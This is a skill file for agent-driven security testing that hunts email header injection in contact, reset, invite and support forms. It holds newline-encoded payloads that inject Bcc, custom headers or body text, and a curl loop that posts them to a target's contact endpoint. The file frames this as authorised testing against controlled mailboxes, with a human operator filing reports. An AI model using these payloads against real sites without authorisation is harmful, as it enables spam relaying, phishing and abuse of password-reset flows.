---
name: hunt-email-injection
part: test
description: "Hunt email header injection in contact, invite, reset, support and share forms. Tests CR/LF, encoded and unicode newlines that add Bcc, Cc, Reply-To or body content, and proves delivery to a controlled mailbox. 中文触发词：邮件头注入、邮件注入、Bcc注入、SMTP注入"
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-email-injection: header and recipient injection

## MISSION
Find a form that places user input into a mail header without normalizing newlines. Prove that an extra recipient, a changed sender, a changed body or a second message reaches a mailbox you control.

## IRON RULES
1. Use only mailboxes you control.
2. Put a unique token in the injected header or body.
3. Test the email field, name field, subject field and message field separately.
4. Test raw, encoded, double-encoded and unicode newline forms.
5. A delivered mail with the token is evidence; a success page is not.
6. Record the full `Received` headers.
7. Do not send to employees; the destination is your inbox.

## DEPTH CONTRACT
- **L1** form sends mail → **L2** input reaches a header → **L3** injected header appears → **L4** extra recipient or body → **L5** reset or invite abuse.
- Exhaustion: every mail-sending form and every newline encoding.
- Re-entry: new form, new template, new mail provider.

## PAYLOADS
```text
test@example.com%0aBcc:canary@oob.example
test@example.com%0d%0aBcc:canary@oob.example
test@example.com%250aBcc:canary@oob.example
test@example.com%E5%98%8ABcc:canary@oob.example
Name%0aX-Injected:yes
Subject%0d%0a%0d%0aInjected body
```

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; E="$O/email"; mkdir -p "$E"
for p in "%0aBcc:canary@oob.example" "%0d%0aBcc:canary@oob.example" "%250aBcc:canary@oob.example"; do
  curl -sk -X POST "https://$T/contact" \
    --data-urlencode "email=test@example.com${p}" \
    --data-urlencode "message=canary" -o "$E/response.html"
  echo "$p -> $?" >> "$E/attempts.txt"
done
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | mail sent but no token | move payload to name, subject, message |
| B | newline stripped | try unicode, double encode, HTML entity |
| C | Bcc appears in headers | capture Received and To |
| D | body injection works | test reset link and invite context |
| E | second message delivered | record message id and timing |

## OUTPUT
```
$O/email/attempts.txt
$O/email/response.html
$O/email/received.eml
```

## HANDOFF
Identity flow -> `identity-impersonation`; SMTP service -> `hunt-metrics-exposure`; report -> `report-director`.

## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.
